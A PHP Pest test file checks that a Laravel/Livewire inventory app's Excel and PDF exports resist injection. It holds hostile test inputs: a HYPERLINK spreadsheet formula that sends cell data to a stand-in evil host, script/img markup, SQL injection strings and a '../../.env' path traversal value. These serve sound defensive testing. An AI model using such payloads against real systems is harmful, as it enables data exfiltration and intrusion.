<?php

use App\Enums\AdjustmentType;
use App\Enums\AuditAction;
use App\Livewire\Inventory\AdjustmentCreateForm;
use App\Livewire\Monitoring\AuditLogs;
use App\Livewire\Monitoring\ExpirationMonitoring;
use App\Livewire\Monitoring\StockMonitoring;
use App\Livewire\Monitoring\StockReconciliation;
use App\Livewire\Monitoring\TransactionHistory;
use App\Models\AuditLogs as AuditLog;
use App\Models\InventoryBatches;
use App\Models\InventoryCategories;
use App\Models\InventoryItems;
use App\Models\StockReceipts;
use App\Models\StorageLocations;
use App\Models\Suppliers;
use App\Models\User;
use Illuminate\Support\Facades\View;
use Illuminate\Testing\TestResponse;
use Livewire\Features\SupportTesting\Testable;
use Livewire\Livewire;

const MONITORING_FORMULA = '=HYPERLINK("https://evil.example/?d="&A1,"Open")';

const MONITORING_MARKUP = '<img src="http://evil.test/x.png"><script>console.log(1)</script>';

beforeEach(function () {
    $this->travelTo('2026-12-07 09:00:00');
    $this->user = User::factory()->create();
    $this->actingAs($this->user);

    InventoryCategories::factory()->create();
});

/**
 * One item with a dated batch and one adjustment, so all five pages have a row, with $text in every
 * user-typed value they print: item name, adjustment reason and audit reason, label and old/new values.
 */
function monitoringSeedText(string $text): void
{
    $receipt = StockReceipts::create([
        'supplier_id' => Suppliers::factory()->create()->id,
        'received_by' => auth()->id(),
        'reference_number' => 'DR-EXP-001',
        'received_date' => today(),
        'delivery_date' => now(),
        'status' => 'complete_delivery',
    ]);

    $batch = InventoryBatches::create([
        'inventory_item_id' => InventoryItems::factory()->create(['name' => $text])->id,
        'stock_receipt_id' => $receipt->id,
        'storage_location_id' => StorageLocations::factory()->create()->id,
        'batch_number' => 'BAT-EXP-1',
        'lot_number' => 'LOT-EXP-1',
        'received_qty' => 100,
        'remaining_qty' => 80,
        'received_at' => now(),
        'expiration_date' => today()->addDays(20),
        'unit_cost' => 10,
    ]);

    Livewire::test(AdjustmentCreateForm::class)
        ->set('form.type', AdjustmentType::Damage->value)
        ->set('form.batch_id', $batch->id)
        ->set('form.quantity', 1)
        ->set('form.reason', $text)
        ->set('form.approved_by', 'Mark Supervisor')
        ->call('save')
        ->assertHasNoErrors();

    AuditLog::create([
        'user_id' => auth()->id(),
        'action' => AuditAction::StatusChanged,
        'auditable_type' => InventoryItems::class,
        'auditable_id' => '1',
        'old_values' => ['remarks' => $text],
        'new_values' => ['remarks' => $text, 'nested' => ['value' => $text], $text => true],
        'reason' => $text,
        'subject_type' => 'requisition',
        'subject_label' => $text,
    ]);
}

/**
 * Every string and formula in the workbook, read with ZipArchive and DOMDocument only.
 *
 * @return array{texts: list<string>, formulas: list<string>}
 */
function monitoringReadXlsx(Testable $component): array
{
    $component->assertFileDownloaded();

    $path = tempnam(sys_get_temp_dir(), 'mon');
    file_put_contents($path, base64_decode($component->effects['download']['content']));

    $zip = new ZipArchive;
    expect($zip->open($path))->toBeTrue();

    $texts = [];
    $formulas = [];

    for ($i = 0; $i < $zip->numFiles; $i++) {
        $name = $zip->getNameIndex($i);

        if (! str_ends_with($name, '.xml')) {
            continue;
        }

        $dom = new DOMDocument;
        expect($dom->loadXML($zip->getFromIndex($i), LIBXML_NONET))->toBeTrue("{$name} is not well-formed XML");

        foreach (['si', 'is'] as $tag) {
            foreach ($dom->getElementsByTagName($tag) as $node) {
                $texts[] = $node->textContent;
            }
        }

        if (str_starts_with($name, 'xl/worksheets/')) {
            foreach ($dom->getElementsByTagName('f') as $node) {
                $formulas[] = $node->textContent;
            }
        }
    }

    $zip->close();
    @unlink($path);

    return ['texts' => $texts, 'formulas' => $formulas];
}

/**
 * The HTML of every PDF view rendered while $export runs.
 */
function monitoringPdfHtml(Closure $export): string
{
    $rendered = [];

    View::composer('pdf.*', function ($view) use (&$rendered) {
        $rendered[] = [$view->name(), $view->getData()];
    });

    $export();

    expect($rendered)->not->toBeEmpty();

    return collect($rendered)->map(fn (array $call) => view($call[0], $call[1])->render())->implode("\n");
}

function monitoringPage(string $component): Testable
{
    return Livewire::withoutLazyLoading()->test($component);
}

dataset('monitoring pages', [
    'stock' => [StockMonitoring::class],
    'expiration' => [ExpirationMonitoring::class],
    'transactions' => [TransactionHistory::class],
    'reconciliation' => [StockReconciliation::class],
    'audit logs' => [AuditLogs::class],
]);

test('stored text and the search term stay inert strings in the Excel export', function (string $page) {
    monitoringSeedText(MONITORING_FORMULA);

    $workbook = monitoringReadXlsx(
        monitoringPage($page)->set('search', '=HYPERLINK')->call('exportXlsx')
    );

    $hostile = array_filter($workbook['texts'], fn (string $text) => str_contains($text, 'HYPERLINK'));

    expect($hostile)->not->toBeEmpty();

    foreach ($hostile as $text) {
        expect($text[0])->not->toBeIn(['=', '+', '-', '@', "\t", "\r"]);
    }

    foreach ($workbook['formulas'] as $formula) {
        expect($formula)->toMatch('/^SUM\([A-Z]+\d+:[A-Z]+\d+\)$/');
    }
})->with('monitoring pages');

test('control characters and oversized text still produce a readable workbook', function (string $page) {
    monitoringSeedText("Bad\x01\x0B name ".str_repeat('x', 200));

    AuditLog::create([
        'user_id' => $this->user->id,
        'action' => AuditAction::StatusChanged,
        'auditable_type' => InventoryItems::class,
        'auditable_id' => '1',
        'old_values' => [],
        'new_values' => ['remarks' => str_repeat('y', 40_000)],
    ]);

    $workbook = monitoringReadXlsx(monitoringPage($page)->call('exportXlsx'));

    expect(max(array_map(mb_strlen(...), $workbook['texts'])))->toBeLessThanOrEqual(32_767);
})->with('monitoring pages');

test('markup in stored text and the search term is escaped in the PDF', function (string $page) {
    monitoringSeedText(MONITORING_MARKUP);

    $html = monitoringPdfHtml(
        fn () => monitoringPage($page)->set('search', '<img src="http://evil.test')->call('exportPdf')->assertFileDownloaded()
    );

    expect($html)->toContain('evil.test')
        ->not->toContain('<img src="http://evil.test')
        ->not->toContain('<script');
})->with('monitoring pages');

test('tampered filters are sanitized before exporting', function (string $page, array $tampered) {
    monitoringSeedText('Gauze Pad');

    foreach (['exportXlsx', 'exportPdf'] as $export) {
        $component = monitoringPage($page);

        foreach ($tampered as $property => $value) {
            $component->set($property, $value);
        }

        $component->call($export)->assertOk()->assertFileDownloaded();
    }
})->with([
    'stock' => [StockMonitoring::class, ['status' => "' OR 1=1 --", 'sortBy' => 'name; DROP TABLE users', 'sortDirection' => 'x', 'category' => '1 OR 1=1', 'perPage' => 0]],
    'expiration' => [ExpirationMonitoring::class, ['status' => 'bogus', 'sortBy' => '(select 1)', 'sortDirection' => 'x', 'location' => '../../.env', 'perPage' => 0]],
    'transactions' => [TransactionHistory::class, ['range' => 'custom', 'from' => '<script>', 'to' => "';--", 'type' => 'x', 'direction' => 'x', 'user' => '1 OR 1=1', 'sortBy' => 'id; --', 'sortDirection' => 'x', 'perPage' => 0]],
    'reconciliation' => [StockReconciliation::class, ['range' => 'custom', 'from' => '<script>', 'to' => "';--", 'status' => 'bogus', 'category' => -1, 'location' => -1, 'sortBy' => 'name; --', 'sortDirection' => 'x', 'exceptionSortBy' => '1 OR 1=1']],
    'audit logs' => [AuditLogs::class, ['action' => 'bogus', 'auditableType' => "x' OR '1'='1", 'from' => '9999-99-99', 'to' => '<script>', 'user' => '1 OR 1=1', 'sortBy' => '(select 1)', 'sortDirection' => 'x', 'perPage' => 0]],
]);

test('paging properties cannot get more rows past the export cap', function (string $export, int $cap) {
    $row = [
        'user_id' => $this->user->id,
        'action' => AuditAction::StatusChanged->value,
        'auditable_type' => InventoryItems::class,
        'auditable_id' => '1',
        'old_values' => '[]',
        'new_values' => '[]',
        'created_at' => now(),
        'updated_at' => now(),
    ];

    collect(range(1, $cap + 1))->chunk(500)->each(
        fn ($chunk) => AuditLog::query()->insert($chunk->map(fn () => $row)->all())
    );

    Livewire::test(AuditLogs::class)
        ->set('perPage', 1)
        ->call('setPage', 2)
        ->call($export)
        ->assertNoFileDownloaded();
})->with([
    'pdf' => ['exportPdf', 1_000],
    'xlsx' => ['exportXlsx', 10_000],
]);

test('guests cannot open the pages the exports live on', function (string $route) {
    auth()->logout();

    $this->get(route($route))->assertRedirect(route('login'));
})->with([
    'monitoring.stock-monitoring',
    'monitoring.expiration-monitoring',
    'monitoring.transaction-history',
    'monitoring.stock-reconciliation',
    'monitoring.audit-logs',
]);

/**
 * Calls an export through a real Livewire /update request, using the snapshot of an already-open page,
 * so the persistent route middleware runs as it does in a browser.
 */
function monitoringExportFromOpenPage(string $html, string $method): TestResponse
{
    preg_match_all('/wire:snapshot="([^"]+)"/', $html, $matches);

    $snapshot = collect($matches[1])
        ->map(fn (string $raw) => html_entity_decode($raw, ENT_QUOTES))
        ->first(fn (string $json) => str_contains(json_decode($json, true)['memo']['name'], 'audit-logs'));

    expect($snapshot)->not->toBeNull();

    return test()->json('POST', route('default-livewire.update'), [
        '_token' => csrf_token(),
        'components' => [[
            'snapshot' => $snapshot,
            'updates' => [],
            'calls' => [['path' => '', 'method' => $method, 'params' => []]],
        ]],
    ], ['X-Livewire' => '1', 'Accept' => '*/*']);
}

test('an open page cannot export once the account is deactivated or signed out', function (string $state, string $method) {
    $html = $this->get(route('monitoring.audit-logs'))->assertOk()->getContent();

    expect(monitoringExportFromOpenPage($html, $method)->json('components.0.effects.download'))->not->toBeNull();

    if ($state === 'deactivated') {
        $this->user->forceFill(['is_active' => false])->save();
    } else {
        auth()->logout();
        $this->flushSession();
    }

    // A real request starts clean. Here the app instance is reused, and Livewire would skip the route
    // middleware it already ran for this path in the control request above.
    Livewire::flushState();

    $response = monitoringExportFromOpenPage($html, $method);

    $this->assertGuest();
    expect($response->getContent())->not->toContain('"download"');
})->with(['deactivated', 'signed out'])->with(['exportPdf', 'exportXlsx']);

test('the browser cannot set a page size that breaks or floods a monitoring page', function (string $page, int $sent, int $kept) {
    monitoringSeedText('Gauze Pad');

    monitoringPage($page)->set('perPage', $sent)->assertOk()->assertSet('perPage', $kept);
})->with('monitoring pages')->with([
    'zero' => [0, 1],
    'negative' => [-5, 1],
    'huge' => [1_000_000_000, 100],
]);

// Rendering the failing case for real is a fatal error that kills the test run, so this bounds the
// text one entry may print instead: about 1,100 characters a row already needs 442 of the 512 MB.
test('one audit entry cannot print enough text to exhaust the memory of a 1,000 row PDF', function () {
    AuditLog::create([
        'user_id' => $this->user->id,
        'action' => AuditAction::StatusChanged,
        'auditable_type' => InventoryItems::class,
        'auditable_id' => '1',
        'old_values' => [],
        'new_values' => array_fill_keys(range(1, 30), str_repeat('W', 400)),
        'reason' => str_repeat('WWWWWWWW ', 120),
    ]);

    $printed = null;

    View::composer('pdf.monitoring-table', function ($view) use (&$printed) {
        $printed = $view->getData()['sections'][0]['rows'][0];
    });

    Livewire::test(AuditLogs::class)->call('exportPdf')->assertFileDownloaded();

    expect(mb_strlen(implode('', array_filter($printed, is_string(...)))))->toBeLessThanOrEqual(1_000);
});

// dompdf's memory climbs steeply with the size of one table.
test('the reconciliation PDF splits long tables so it fits in memory at the row cap', function () {
    InventoryItems::factory()->count(60)->create();

    $html = monitoringPdfHtml(fn () => monitoringPage(StockReconciliation::class)->call('exportPdf')->assertFileDownloaded());

    $dom = new DOMDocument;
    @$dom->loadHTML($html);

    foreach ($dom->getElementsByTagName('tbody') as $body) {
        expect($body->getElementsByTagName('tr')->length)->toBeLessThanOrEqual(50);
    }

    expect($dom->getElementsByTagName('tbody')->length)->toBeGreaterThanOrEqual(2);
});
